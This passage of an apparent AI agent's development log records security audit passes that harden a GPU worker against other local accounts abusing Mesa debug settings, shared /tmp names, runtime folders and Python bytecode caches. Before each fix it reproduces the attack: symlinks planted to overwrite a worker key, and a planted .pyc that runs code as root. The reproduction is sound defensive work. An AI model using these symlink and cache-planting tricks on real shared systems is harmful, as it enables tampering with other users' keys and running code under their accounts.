5. **One knob, not two.** Rather than trying to keep `LLM_VK_DEVICE` and Mesa's select setting in agreement, llama-cli only gets the project's own knob. Fewer ways to say the same thing means fewer ways for them to disagree.

## 2026-12-13 — 0.5.182: Debug flags that write files never reach llama-cli (`debug-flags-v1`, code audit hundred-and-sixth pass)

**Why this, this hour.** CI on 0.5.181 (`4e693f8`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it waits for your review) and `main` hasn't moved. Every unchecked task still needs the rig or a decision from you, so this is another audit pass, on a lead 0.5.180 left: "`RADV_DEBUG` still passes; in 26.2 one of its flags writes `/tmp/radv_bo_history.log`, a fixed name in a shared folder."

**The problem, in plain words.** `RADV_DEBUG` is a list of switches for the AMD driver (`nodcc,zerovram`...). Most are workarounds a rig might really need, so it was let through to llama-cli. But a few switches make the driver write a log file, and some of those logs have the **same name every time, in `/tmp`**, the folder every account on the machine can write in. Someone else on the rig can put a link there first, pointing at the worker's key; when the driver "writes its log", it wrecks the key instead. That's the same hole `gpu-writes-v1` closed for named settings, back through a flag.

Downloaded the eight Ubuntu Mesa packages the survey lists again (hashes match), unpacked them (nothing installed or run) and read the AMD driver's text:

```
pso_history  -> /tmp/radv_pso_history.log   in 25.2.8 (Ubuntu 24.04 today) and 26.2.8
hang         -> /tmp/radv_bo_history.log    in 26.2.8 (plus hang reports under HOME since 21.2)
all          -> every flag
```

There's no `bo_history` flag (last time's note had that wrong): `bo_history` is a report file's name; in 26.2 the `/tmp` log comes with `hang`.

**Shown first (0.5.181)**, through what llama-cli is handed and the start-up note:

```
RADV_DEBUG=pso_history  -> reached llama-cli | start-up note: []
RADV_DEBUG=hang         -> reached llama-cli | start-up note: []
RADV_DEBUG=all          -> reached llama-cli | start-up note: []
```

**What shipped**
- `app/gpu_files.py`: `WRITE_FLAGS` (`RADV_DEBUG`: `hang`, `pso_history`, `dump_trap_handler`, `dumpibs`). A list naming one of them, or `all`, is **held back whole**, dropped not refused: AI jobs still run, and the note says what to take out: `RADV_DEBUG is set but is never passed to llama-cli (debug-flags-v1: pso_history writes files).` Flags are split like Mesa does (commas, spaces) plus `;`, `:` and tabs, ignoring case, so nothing Mesa obeys slips by; only whole flags count. A list without one passes exactly as written. Rule 12 written up in the module.
- `app/llm_runner.py`: leaves out `gpu_files.withheld(env)` (the fixed list plus flagged lists).
- `tests/mesa_survey/`: format 2 adds `evidence` (which releases have each flag and file name) and `radv_tmp_names` (every `/tmp/...` name in each release's AMD driver, 13 in all). Rebuilt byte for byte; the 111 setting names are unchanged.
- `tests/test_gpu_files.py`: a reason for each `/tmp` name (captures named from the time that only held-back switches write, `XXXXXX` names made fresh, names only held-back settings use). **A test fails when a new survey, CI's Mesa or a rig's Mesa has a `/tmp` name nobody has looked at.** One is listed as open, honestly: `/tmp/xdg-runtime-mesa-<n>` (26.2 only).
- Docs: prototype README (new section, and the old `bo_history` note corrected), TASKS, ROADMAP, changelog and status line; version 0.5.182.

**Proof**
- **25 new test cases** (171 in `test_gpu_files.py`, all pass with the real Mesa 25.2.8 installed), including the real worker path with a stand-in llama-cli that prints the `RADV_DEBUG` it got (`pso_history`, `nodcc,hang`, `all` -> unset; `nodcc,zerovram` -> passed as is). They all fail or error on 0.5.181.
- **Broke it on purpose 11 ways, 11 caught**: a flag left out, a misspelled flag, `all` not read, split on commas only, case compared, the start-up note missing it, `llm_runner` unwired, part of a word counted (`nohang`), the note not naming the flags, the `/tmp` reader needing a NUL first (it then missed 20.0.4's `/tmp/radv_server_%s_%u`, which I'd also missed on the first try), the evidence reader taking parts of words.
- Lint (ruff) clean on the changed files.
- **Full suite (one process, umask 022, `ulimit -n 1024`, no .pyc files, like CI): 4,752 passed, 5 skipped, 0 failed (11 m 56 s).** The 30 test files that mention the docs, plus the GPU and runner tests, re-run after the doc edits: 1,052 passed, 2 skipped.

**Honest limits.** Read from the drivers' text, not watched: the AMD driver only starts on an AMD card, so no file was seen being written. That `hang` is what switches on 26.2's `/tmp/radv_bo_history.log` is inferred from where the string sits; if it's another flag, the `/tmp` names test still lists the file. Where `dump_trap_handler` and `dumpibs` write wasn't confirmed; they're held back because their names say "dump", and a compute run loses nothing without them. This cloud machine has Linux's link protections (`fs.protected_symlinks`, `fs.protected_regular`) switched off; Ubuntu's defaults switch them on, which would block the trick in `/tmp`, but the rig shouldn't rely on that. Next lead: `/tmp/xdg-runtime-mesa-<n>`. No GPU ran here; the RX 470s still need Phase 3.

**What you learned**
1. **One setting can hold many switches.** `RADV_DEBUG=nodcc,hang` is one name but two switches. Checking only the name ("is `RADV_DEBUG` safe?") misses what's inside it.
2. **`/tmp` is a shared hallway.** Any account can leave things there. A program that always writes to the same name in `/tmp` can be tricked into writing somewhere else through a link someone left first. Random names (`fileXXXXXX`) are safe; fixed names aren't.
3. **"All" is a switch too.** `RADV_DEBUG=all` turns on every flag, including the risky ones, without ever spelling them.
4. **When unsure, be stricter than the program.** Mesa ignores `HANG` in capitals; the worker holds it back anyway. Being stricter than needed costs a debug message; being looser costs a key.
5. **Correct your own notes.** Last session's log said a flag called `bo_history` writes the file. Reading the driver's flag list showed there's no such flag; the log entry is now corrected rather than quietly left.

## 2026-12-13 — 0.5.183: Mesa's own folder in `/tmp` is checked by Mesa itself (`tmp-folder-v1`, code audit hundred-and-seventh pass)

**Why this, this hour.** CI on 0.5.182 (`6ce3978`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it waits for your review) and `main` hasn't moved. Every unchecked task still needs the rig or a decision from you, so this is another audit pass, on the lead 0.5.182 left listed as open in its own test: `/tmp/xdg-runtime-mesa-<n>`, a fixed name in `/tmp` found only in Mesa 26.2.

**The question, in plain words.** Last pass showed that a driver writing to the *same name in `/tmp` every time* can be tricked: another account leaves a link there first, and the driver's write lands on the worker's key. Mesa 26.2 has a fixed folder name in `/tmp` too. Is it the same hole?

Downloaded the eight Ubuntu Mesa packages again (all eight hashes match the survey), unpacked them (nothing installed or run), and read the code around that name in the 26.2.8 AMD driver with `objdump`. The function names itself in its error messages (`get_or_create_user_temp_dir`), and one place in the driver calls it:

```
memfd_create("mesa-shared")          -> works on any normal Linux: done, nothing below runs
only if that fails:
  XDG_RUNTIME_DIR set?               -> use it
  else /tmp/xdg-runtime-mesa-<uid>:
    stat: missing                    -> mkdir 0700
          not a folder               -> "exists but is not a directory", give up
          owner isn't this account   -> "exists but has wrong owner", give up
  mkostemp("<dir>/mesa-shared-...-XXXXXX")  (random name, owner-only), unlink at once
```

So no: another account making that folder first only stops a fallback that normally never runs. Releases before 26.2 don't read `XDG_RUNTIME_DIR` in the AMD driver at all (`memfd_create` only, 22.0.1 onward).

**What shipped (no change to what the worker does)**
- `tests/mesa_survey/make_mesa_survey.py`: also records per release `memfd_create`, `XDG_RUNTIME_DIR`, the file pattern, the `/tmp` folder name and both refusal messages. Rebuilt the survey from the eight packages; checked first that the old tool rebuilds the committed file byte for byte, and after the change everything but the new evidence lines is identical.
- `tests/test_gpu_files.py`: the folder moves from "open" to "looked at", with its reason. **New standing rule:** any surveyed release, or the Mesa installed on CI or a rig, with the fixed folder name but without Mesa's owner check (or `memfd_create`) fails the tests. If a future Mesa drops the check, it gets noticed instead of trusted.
- `app/gpu_files.py` module notes and a new prototype README section; TASKS, ROADMAP, changelog; version 0.5.183.

**Proof**
- **4 new tests** (175 in `test_gpu_files.py`, all pass with Ubuntu 24.04's real Mesa 25.2.8 installed here). **2 fail with 0.5.182's survey files** (the check wasn't recorded).
- **Broke it on purpose**: a copy of the real 26.2.8 AMD driver with "wrong owner" changed to "wrong 0wner" fails the installed-driver check, and the untouched copy passes; a release with the folder name and any one of the three guards missing, or present only in another release, is caught (checked for each guard). My own first version of the guard check subtracted release lists the wrong way and would have missed that last case; the synthetic test caught it before commit.
- Lint (ruff) clean on the changed files.
- **Full suite (one process, umask 022, `ulimit -n 1024`, no .pyc files, like CI): 4,757 passed, 4 skipped, 0 failed (11 m 32 s).** That is the 4 new tests on top of 0.5.182's 4,757 (4,761 in all).

**Honest limits.** Read from machine code, not watched: making `memfd_create` fail needs the 26.2 driver running, which needs a newer Ubuntu than this machine (and an AMD card for that driver). `stat` follows links, so a planted link to one of the worker's own folders passes Mesa's owner check; the random file is then made and removed there, which overwrites nothing (and Ubuntu's `fs.protected_symlinks` blocks following another account's link in `/tmp`). `XDG_RUNTIME_DIR` is still passed to llama-cli untouched, and Mesa doesn't check *that* folder's owner; with a shared one the worst is an owner-only file left behind, and only after `memfd_create` fails. No GPU ran here; the RX 470s still need Phase 3.

**What you learned**
1. **Not every lead is a bug.** A fixed name in `/tmp` looked like last hour's hole. Reading what the program does with it showed the program already defends itself. Writing "looked at, safe, and here's why" is real work too.
2. **"Who owns it?" is the key question for shared folders.** Anyone can *make* a folder in `/tmp`, but nobody can make one that's *owned by you*. Mesa checks the owner, so a fake folder gets refused.
3. **A fallback only matters when the main path fails.** `memfd_create` makes a file that lives only in memory, with no name anyone could hijack. The `/tmp` folder is plan B, and plan B almost never runs.
4. **Turn a finding into a tripwire.** Instead of just noting "Mesa checks the owner", a test now fails if a Mesa release ever has the folder without the check. Safety that depends on someone else's code should be re-checked automatically when that code changes.
5. **Test the test.** The first version of the new check had a logic slip that would have let a bad release through. A small made-up example caught it in seconds.

## 2026-12-13 — 0.5.184: The runtime folder llama-cli gets must be private (`runtime-dir-v1`, code audit hundred-and-eighth pass)

**Why this, this hour.** CI on 0.5.183 (`3f1806f`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it waits for your review) and `main` hasn't moved. Every unchecked task still needs the rig or a decision from you, so this is another audit pass, on the limit 0.5.183 wrote down: "`XDG_RUNTIME_DIR` is still passed to llama-cli untouched, and Mesa doesn't check *that* folder's owner."

**The problem, in plain words.** When the GPU driver needs a scratch file for GPU memory and the normal memory-only way (`memfd_create`) fails, Mesa makes the file in the folder `XDG_RUNTIME_DIR` names, then removes its name right away. It never checks who else can use that folder. If it's a shared folder, another account can grab the file (rename it) in the split second before Mesa removes the name, and the file then stays there after the job.

Last hour this was only read from RADV 26.2's machine code. This hour I found this cloud machine ships a **real Mesa 26.0.8 driver** (lavapipe, a CPU Vulkan driver in `/opt/lavapipe`) with the same fallback, so it could be watched instead of guessed.

**Shown first (0.5.183)**, with that driver, the environment the real `llm_runner.child_env` builds, `memfd_create` made to fail by a 15-line `LD_PRELOAD` stand-in (as on a kernel or sandbox without it), and the real `nobody` account renaming any `mesa-shared-*` file it saw in a shared (0777) folder:

```
XDG_RUNTIME_DIR handed to llama-cli: /home/claude/xdg-demo/shared
start-up notes: []
Mesa made its memory files in: ['/home/claude/xdg-demo/shared']
left behind in the shared folder after 100 runs: kept-0 ... kept-19 (1 MiB each, -rw------- root)
nobody: cat kept-0 -> Permission denied
```

So: nothing readable leaked to `nobody`, but copies of GPU memory (for llama-cli that's model buffers and the hidden test's tokens) piled up on disk in a folder another account controls. Small, but exactly the kind of "data the worker never meant to keep" these passes close.

**What shipped**
- `app/gpu_files.py`: `runtime_dir_problem()` and rule 13 (`runtime-dir-v1`). `XDG_RUNTIME_DIR` reaches llama-cli only when it is a full path to a folder owned by the worker's account, mode 700, in folders nobody else can swap. That's the XDG Base Directory spec's own requirement, so a normal `/run/user/<uid>` passes unchanged. Otherwise it is **held back, not refused**: AI jobs still run and the start-up note says why, e.g. `XDG_RUNTIME_DIR is set but is never passed to llama-cli (runtime-dir-v1: /srv/shared is open to other accounts (mode 777); it must be mode 700).` An empty value is dropped quietly (checked: Mesa 26.0.8 treats empty as unset). `python -m app.gpu_files` prints the same note and names the rule in `--help`.
- `tests/test_gpu_files.py`, `tests/test_run_files.py`: the worker test fixtures clear `XDG_RUNTIME_DIR`, so a developer's own setting can't change the start-up-note tests.
- Docs: prototype README (new section; 0.5.183's limit now points to it), TASKS, ROADMAP, changelog; version 0.5.184.

**Proof**
- Same 100 runs after the fix: `XDG_RUNTIME_DIR handed to llama-cli: (held back)`, Mesa's files went to `/tmp/xdg-runtime-mesa-0` (its own checked folder), **0 left behind** in the shared folder.
- **24 new test cases** (199 in `test_gpu_files.py`): private folders, links to them and private folders inside sticky `/tmp`-like folders pass; every mode with a group or other bit (777, 1777, 755, 750, 710, 701, 720), a missing folder, a relative path, a file, another account's folder (root-only) and a folder inside one others can write are held back; start-up note, command-line note, `--help`; and the real runner with a stand-in llama-cli that prints what it got (700 passed; 777 and 755 unset). **23 of 24 fail or error on 0.5.183** (5 of those only because the fixture names the new setting).
- **Broke it on purpose 9 ways, 9 caught**: no mode check, group access allowed, no owner check, folders above not checked, `llm_runner` unwired, no start-up note, note without the reason, `lstat` instead of `stat` (a link to a private folder would be refused), an empty value passed.
- Lint (ruff) clean on the changed files.
- **Full suite (one process, umask 022, `ulimit -n 1024`, no .pyc files, like CI): 4,768 passed, 17 skipped, 0 failed (11 m 59 s).** 24 more tests than 0.5.183's 4,761; 13 more skipped because this fresh machine has no Ubuntu Mesa installed (those real-driver tests run on CI's runner). The changed test files plus the docs-reading ones, re-run after the doc edits: 345 passed, 12 skipped.

**Honest limits.** `memfd_create` was made to fail on purpose; on a normal rig it works and none of this runs. The race was won 20 times in 200 files by a tight loop on a 2-core machine. The driver watched is lavapipe (CPU), not RADV (no AMD card here); the survey shows RADV has the same fallback from 26.2. `gpu_run`, the one-run test recorder, still passes your shell's `XDG_RUNTIME_DIR` to what it records. Like the other file rules, this protects you from *other accounts*, not root. No GPU ran here; the RX 470s still need Phase 3.

**What you learned**
1. **A fallback is still code that runs.** Mesa's plan A (a memory-only file) has no name to attack. Plan B (a file in a folder) does. Security reviews have to look at plan B too, because "when plan A fails" is exactly what an attacker or an odd machine arranges.
2. **"Check the folder, not just the file."** Mesa made its file safely (random name, owner-only). The weak spot was the folder it put it in: in a shared folder, someone else can move your file even if they can't open it.
3. **Use the rule the standard already wrote.** The XDG spec says the runtime folder must be yours and mode 700. Enforcing that exact sentence is easier to explain and less likely to be wrong than inventing our own rule.
4. **Watching beats reading.** Last hour's conclusion came from reading machine code. This hour a real driver on this machine let me *see* the files appear and get grabbed, which turned "probably minor" into a measured 20-in-100.
5. **Drop, don't refuse, when the setting isn't needed.** llama-cli doesn't need `XDG_RUNTIME_DIR` to compute anything, so a bad value is simply not passed and AI jobs keep running, with a note so you know.

## 2026-12-13 — 0.5.185: A recording only runs what no other account can change (`record-files-v1`, code audit hundred-and-ninth pass)

**Why this, this hour.** CI on 0.5.184 (`c10efd6`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it waits for your review) and `main` hasn't moved. Every unchecked task still needs the rig or a decision from you, so this is another audit pass, starting from the limit 0.5.184 wrote down: "`gpu_run`, the one-run test recorder, still passes your shell's `XDG_RUNTIME_DIR`."

**The bigger gap behind it.** Pulling on that thread showed it wasn't just one setting. Over the last 40-odd passes every "who else can change this file?" rule (the llama-cli program, the model, GPU driver files, Vulkan layers, the loader's settings file, `.drirc`, the shader cache) was wired into the **worker only**. `gpu_run`, the tool you'll run *first* on the rig in Phase 3, checked none of them.

**Shown first (0.5.184)**, with the real Vulkan loader on this machine, a stand-in program that starts Vulkan like llama.cpp, and the real `nobody` account planting a "driver" in a shared folder named by `VK_DRIVER_FILES`:

```
shared drivers folder: 0o777   manifest owner uid: 65534 (nobody)
exit_ok: True
recorded: {'VK_DRIVER_FILES': '/tmp/bnh-repro-.../shared'}
findings: ... "Settings from your shell that can change what runs were recorded (VK_DRIVER_FILES)" ...
planted code ran: True  ('my own test prompt', written by uid 0)
```

`nobody`'s code ran inside the recording as the rig's owner and read the prompt file, while the report looked complete.

**What shipped**
- `app/gpu_run.py`: `file_problems()` and `record-files-v1`. Before any card is locked or anything is hashed or started, the recording checks the program (along the path as written *and* the real file behind a link), every file an argument names (`--model=path` too), and the GPU driver files, layers, loader settings, `.drirc` and shader cache of the environment the program will really get (your shell plus `--env`). Any problem: refused, exit 2, no report, every problem listed, pointing to `python -m app.gpu_files`. A non-private `XDG_RUNTIME_DIR` is now **not passed** (`runtime-dir-v1`, same rule as the worker); the run goes on and the report says so (`command.runtime_dir` and a finding). Every report carries `command.files_rule`. `--help` names the rule.
- `tests/test_record_files.py` (new, 26 tests); `tests/test_run_env.py` now gives its recordings a real private HOME and a real driver manifest (its made-up `/srv/rig` path is now refused, as it should be).
- Docs: prototype README section (and the 0.5.184 limit now points to it), TASKS, ROADMAP, changelog; version 0.5.185.

**Proof**
- Same repro after the fix: `REFUSED: record-files-v1: ... other users can add files to the Vulkan drivers folder named by VK_DRIVER_FILES ...`, `planted code ran: False`.
- **26 new tests, 23 fail on 0.5.184** (the other 3 check things that were already true: a program in a sticky folder still runs, a private runtime folder is passed, the rule matches the worker's).
- **Broke it on purpose 12 ways, 12 caught**: no driver / argument / program check, program checked by its real path only, checked against your shell instead of the program's environment (misses `--env`), refusal unwired, runtime folder still passed, its finding or record missing, an empty one passed, `files_rule` missing, check moved after the card lock.
- Lint (ruff) clean on the changed files.
- **Full suite (one process, umask 022, `ulimit -n 1024`, no .pyc files, like CI): 4,794 passed, 17 skipped, 0 failed (11 m 32 s).** 26 more than 0.5.184's 4,768; the 17 skips are the real-Ubuntu-Mesa tests this machine can't run (CI runs them). The docs-reading tests, re-run after the doc edits: all pass.

**Honest limits.** `gpu_run` is the debugging tool, so it still passes the Mesa/RADV settings the worker holds back (debug flags, dump and log paths, shader replacement folders) and records them; those name folders too, and checking them in a recording is a possible next pass. Files a program opens that its arguments don't name aren't covered. Like every file rule, this protects you from other accounts, not root or programs running as you. No GPU ran here; the RX 470s still need Phase 3.

**What you learned**
1. **A fix in one place isn't a fix everywhere.** The same "load a GPU driver" step happens in the worker *and* in the test recorder. Fixing only the worker left a side door open in the tool you'll use first.
2. **A record is only as honest as what it can't see.** The report hashed the program and listed the setting, so it *looked* complete, but the code that actually ran came from somewhere it never checked.
3. **Check the environment the program gets, not the one you have.** `--env` adds settings after your shell's; checking only your shell missed them (one of the deliberate breaks proved it).
4. **Check before you lock or start anything.** Refusing early means a bad setup never touches a card, never writes a half report, and tells you every problem at once.
5. **Old tests can encode old assumptions.** Two tests used a made-up home folder that doesn't exist; the new rule rightly refuses that, so the tests were fixed to use a real private folder instead of weakening the rule.

## 2026-12-13 — 0.5.186: A recording checks the places Mesa's debugging settings name (`record-paths-v1`, code audit hundred-and-tenth pass)

**Why this, this hour.** CI on 0.5.185 (`c58fbe3`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it waits for your review) and `main` hasn't moved. Every unchecked task still needs the rig or a decision from you, so this is another audit pass, starting from the limit 0.5.185 wrote down: "`gpu_run` still passes the Mesa/RADV settings the worker holds back (dump and log paths, shader replacement folders) and records them; those name folders too."

**Shown first (0.5.185)**, with a real Mesa 26.0.8 driver (lavapipe, the CPU driver on this machine), a stand-in llama-cli that starts Vulkan and builds one compute pipeline like llama.cpp, the real `gpu_run.run` and the real `nobody` account. Mesa names each dumped GPU program after the shader's hash, which anyone can work out:

```
MESA_SPIRV_DUMP_PATH=/tmp/bnh-paths-repro/shared   (chmod 777)
nobody: ln -s .../keys/worker_key.json shared/0xe3fa4e...1594.comp
exit: 0   recorded: {'MESA_SPIRV_DUMP_PATH': '/tmp/bnh-paths-repro/shared'}
worker key now: 03022307 (140 bytes) -> OVERWRITTEN

MESA_SPIRV_READ_PATH=<same folder>, nobody's file at that name
output: "pipeline failed -4"   (nobody decided what Mesa built)
```

**What shipped**
- `app/gpu_files.py`: rule 14, `place_problems()` and `record-paths-v1`. Each held-back setting is now classified from the Mesa source (25.2.8 and 26.2.8, 21.2.6 for the old RADV names, downloaded from Ubuntu's archive and only read): `PLACE_FOLDERS` (dump and replacement folders), `PLACE_FILES` (log, trace, stats, trigger and config files), `CACHE_NAME_LISTS` (shader-database names read inside the cache folder), or `NOT_PLACES` with what it is. Folders must exist, be yours or root's and closed to new files from others (sticky or not); files Mesa reads in them must be unchangeable by others; a named file's folder follows the same rule and an existing file must be safe; database names may not leave the cache with `..`.
- `app/gpu_run.py`: the check runs with the other `record-files-v1` checks, on the environment the program gets (`--env` included), before any card is locked; problems refuse the recording (exit 2, no report). Reports carry `command.paths_rule`; `--help` and the module notes name the rule.
- `tests/test_record_paths.py` (new, 47 tests, 4 with the real driver and `nobody`).
- Docs: prototype README section (and the 0.5.185 limit now points to it), TASKS, ROADMAP, changelog; version 0.5.186.

**Proof**
- Same repro after the fix: `REFUSED: record-files-v1: ... other users can add files to the folder named by MESA_SPIRV_DUMP_PATH (...) (record-paths-v1) ...`, key intact; the read folder refused too, and after `chmod go-w` still refused for `nobody`'s leftover file ("belongs to another user (uid 65534)"). A private dump folder still got its dump.
- **47 new tests, 35 fail with the check taken out** (the other 12 check things that were already true, like your own folders passing).
- **Broke it on purpose 16 ways, 16 caught** (unwired; folders, files, existing files or a file's folder unchecked; sticky allowed; missing folder allowed; read folder's files unchecked; relative names from the wrong folder; `..` allowed; list file unread; checked against your shell instead of the program's environment; checked after the card lock; `paths_rule` missing; rule tag missing; a held-back name left unclassified).
- Lint (ruff) clean on the changed files.
- **Full suite (one process, umask 022, `ulimit -n 1024`, no .pyc files, like CI): 4,841 passed, 17 skipped, 0 failed (13 m 26 s).** 47 more than 0.5.185's 4,794; the 17 skips are the real-Ubuntu-Mesa tests this machine can't run (CI runs them). The docs-reading tests, re-run after the doc edits: all pass.

**Honest limits.** Some held-back settings name no place but make Mesa write in `/tmp` under fixed or time-made names (`RADV_DEBUG=pso_history`, `MESA_VK_TRACE`, `RADV_THREAD_TRACE`); a recording still passes them, so where the kernel's `fs.protected_symlinks` is off (on in stock Ubuntu, off on this cloud machine) a planted `/tmp` link could still be written through: a possible next pass. Which file each setting opens comes from reading Mesa's code; only the SPIR-V dump and replacement were seen happening, on the CPU driver. Like every file rule, this protects you from other accounts, not root or programs running as you. No GPU ran here.

**What you learned**
1. **A debugging switch is still a door.** "Dump every GPU program to this folder" sounds harmless, but if someone else can put a link in that folder, the dump writes wherever the link points (here, over your worker key).
2. **Predictable names are the problem, not the folder alone.** Mesa names its dump after the shader's hash; anyone with llama.cpp's shaders can work it out and be waiting with a link. That's why the rule refuses shared folders even with the sticky bit.
3. **Reading and writing need different checks.** For a folder Mesa writes in, "nobody else can add files" is enough; for one it reads from, every file already there must be yours too (the leftover `nobody` file was still refused after `chmod go-w`).
4. **Go to the source when docs are thin.** Whether `MESA_DISK_CACHE_READ_ONLY_FOZ_DBS` takes full paths or names inside the cache wasn't documented clearly; Mesa's own code (`"%s/%s.foz"`) settled it, so the check matches what Mesa really does.
5. **Make the list prove itself complete.** A test fails if a held-back setting isn't classified, so the next Mesa setting someone adds can't slip through unexamined.

## 2026-12-13 — 0.5.187: A recording checks /tmp when a Mesa setting writes there (`record-tmp-v1`, code audit hundred-and-eleventh pass)

**Why this, this hour.** CI on 0.5.186 (`2f27725`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it waits for your review) and `main` hasn't moved. Every unchecked task still needs the rig or a decision from you, so this is another audit pass, starting from the limit 0.5.186 wrote down: "some held-back settings name no place but make Mesa write in `/tmp` under fixed or time-made names; a recording still passes them."

**Shown first (0.5.186)**, on this cloud machine, whose kernel has `fs.protected_symlinks=0`, with the real `gpu_run.run`, the real `nobody` account and a stand-in llama-cli that opens `/tmp/radv_pso_history.log` for writing when `RADV_DEBUG` names `pso_history`, as RADV does at device start (no RADV device here, so the writer is a stand-in):

```
fs.protected_symlinks = 0  protected_regular = 0
nobody's link: /tmp/radv_pso_history.log -> .../keys/worker_key.json  owner uid 65534
recording: exit_ok True  recorded {'RADV_DEBUG': 'pso_history', ...}
worker key now: 'PSO history: pipeline 0x1234\n'  -> OVERWRITTEN
same run with protected_symlinks=1 -> the open fails, key intact
```

**What shipped**
- `app/gpu_files.py`: rule 15, `tmp_writers()`, `tmp_problems()` and `record-tmp-v1`. `TMP_SETTINGS` (`MESA_VK_TRACE`, `RADV_THREAD_TRACE`, `RADV_THREAD_TRACE_TRIGGER`, `RADV_SECURE_COMPILE_THREADS`, counted when present even empty) and `TMP_FLAGS` (`RADV_DEBUG` `pso_history` and `hang`, plus `all`, read like the worker reads flags). When one is set: a private `/tmp` is fine; a shared one must be root's sticky 1777 folder with the kernel's `protected_symlinks`, `protected_hardlinks` and `protected_regular` on (read from `/proc/sys/fs`, unreadable = off); a fixed name already there must be your own plain file with one name. `TMP_NAMES` classifies all 13 `/tmp` names in the eight surveyed Mesa releases (fixed, worked out, random, checked by Mesa).
- `app/gpu_run.py`: the check runs with the other `record-files-v1` checks, on the environment the program gets (`--env` included), before any card is locked; problems refuse the recording (exit 2, no report). Reports carry `command.tmp_rule`; `--help` and the module notes name the rule.
- `tests/test_record_tmp.py` (new, 46 tests, 3 with the real `nobody` account, one of them following the real kernel's switches).
- Docs: prototype README section (and the 0.5.186 limit now points to it), TASKS, ROADMAP, changelog; version 0.5.187.

**Proof**
- Same repro after the fix: `REFUSED: record-files-v1: ... RADV_DEBUG=pso_history makes Mesa write in /tmp under names anyone can work out (links followed), and the kernel switches ... are off (fs.protected_symlinks=0, fs.protected_regular=0) ...`, key intact.
- The real-kernel test was also run once with the switches turned on for a moment (then set back): the recording ran and the kernel refused the write. Key intact both ways.
- **6 of the 46 fail with the check unwired from the recording** (the other 40 test the new check directly; it didn't exist on 0.5.186).
- **Broke it on purpose 16 ways, 16 caught**: unwired, switches ignored, unreadable counted as on, the hard-link switch dropped, `all` or capitals not read, fixed names unchecked, another account's file / a hard link / a link / a folder at the fixed name allowed, sticky bit or root ownership not required, empty values ignored, `tmp_rule` missing, a private `/tmp` treated as shared. (The first round caught 14 of 15: dropping the hard-link switch slipped through because the tests looped over the list itself, so a test now pins the list.)
- **CI caught one thing this machine didn't.** The first push failed 15 of the new tests on GitHub: CI runs as a normal user, so the stand-in `/tmp` the tests make was that user's, not root's, and the rule (rightly) called it unusual. The rule now names the owner the real `/tmp` must have (`TMP_OWNER`, root, pinned by a test) and the tests point it at whoever runs them. Re-run here as root and as the `nobody` account: all pass.
- Lint (ruff) clean on the changed files.
- **Full suite (one process, umask 022, `ulimit -n 1024`, no .pyc files, like CI): 4,887 passed, 17 skipped, 0 failed (9 m 24 s).** 46 more than 0.5.186's 4,841; the 17 skips are the real-Ubuntu-Mesa tests this machine can't run (CI runs them). The docs-reading tests, re-run after the doc edits: all pass.

**Honest limits.** Names made from the time can't be checked ahead; for those the kernel's switches are the protection, and this rule only makes sure they are on. Captures Mesa writes in `/tmp` get your normal file permissions, so other accounts may be able to read them; delete them after debugging. Which file each setting writes comes from Mesa's code and driver text; no RADV driver wrote one here. Like every file rule, this protects you from other accounts, not root or programs running as you. No GPU ran here.

**What you learned**
1. **A setting can write files without naming any.** `RADV_DEBUG=pso_history` looks like a harmless flag, but Mesa's code has the file name `/tmp/radv_pso_history.log` built in, and a name everyone knows ahead of time is a name someone else can booby-trap with a link.
2. **The kernel has a guard for exactly this.** `fs.protected_symlinks` stops you following another account's link in a shared sticky folder like `/tmp`. Turning it on for one run here turned "key overwritten" into "write refused" with no code change at all.
3. **Check the guard instead of assuming it.** Ubuntu turns these switches on by default, but containers and some setups turn them off (this machine has it off). Reading `/proc/sys/fs` takes microseconds and removes the guesswork.
4. **Three switches, three different tricks.** Links (followed to your file), hard links (a second name for your key) and someone else's file (you write your data into it). Each switch covers one; you need all three.
5. **A test that loops over a list can't notice the list shrinking.** Deleting a switch from the list made one parametrized test quietly run one fewer case. Pinning the exact list in its own test caught it.
6. **Run the tests as the user CI is.** Everything passed here as root, and 15 tests failed on GitHub, where tests run as an ordinary account. A rule about *who owns a folder* behaves differently depending on who you are, so its tests should be run both ways.

## 2026-12-13 — 0.5.188: The bytecode cache folder follows the code rules (`pycache-prefix-v1`, code audit hundred-and-twelfth pass)

**Why this, this hour.** CI on 0.5.187 (`d2d0275`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it waits for your review) and `main` hasn't moved. Every unchecked task still needs the rig or a decision from you. The site checks were re-run first: links, share cards, forms and accessibility all pass, and every page fits a 390 px phone screen with no sideways scroll (two pages looked too wide when opened as local files, but that was only the `/assets/` links not loading that way; over a real web server all 12 fit). So this is another audit pass, this time stepping back from Mesa to the worker's own Python: `code-files-v1` checks every folder on `sys.path`, but Python can be told to keep its compiled `.pyc` files somewhere else entirely.

**Shown first (0.5.187)**, on this cloud machine with the real `nobody` account. The owner sets `PYTHONPYCACHEPREFIX=/tmp/bnh-pyc-repro` (not made yet); `nobody` makes it first and writes a cache for `app/screen.py` with a header built from the source's time and size (anyone who can see the file can read those):

```
planted /tmp/bnh-pyc-repro/home/claude/boatsnhoes.meme/prototype/app/screen.cpython-313.pyc
drwxr-xr-x nobody nogroup /tmp/bnh-pyc-repro
pycache_prefix: /tmp/bnh-pyc-repro
code_files.problems(): []
import app.screen  ->  proof: ran as uid 0
```

No link is involved, so the kernel switches from 0.5.187 (`fs.protected_symlinks` and friends) don't help: this works on stock Ubuntu.

**What shipped**
- `app/code_files.py`: rule 6, `pycache-prefix-v1`. When `sys.pycache_prefix` is set (from `PYTHONPYCACHEPREFIX` or `-X pycache_prefix`), that folder is walked like a code folder (rules 1 and 2: yours or root's, nobody else can add or change files, sticky no excuse), the folders above it follow rule 3, and a folder that doesn't exist yet must not be creatable by others (a sticky `/tmp` included). The fix offered for that case is a folder of your own (`mkdir -m 700 ~/.cache/bnh-pycache`) or unsetting the variable, not `chmod go-w /tmp`. Relative settings are read from the current folder, as Python does; one naming a file is skipped. `problems()` takes `cache_prefix=` (default: this process's).
- `tests/test_pycache_prefix.py` (new, 24 tests, 1 with the real `nobody` account that also shows the owner's Python really running the planted cache).
- Docs: prototype README section, TASKS (and the audit list, which was missing the 0.5.187 pass too), ROADMAP, changelog; version 0.5.188.

**Proof**
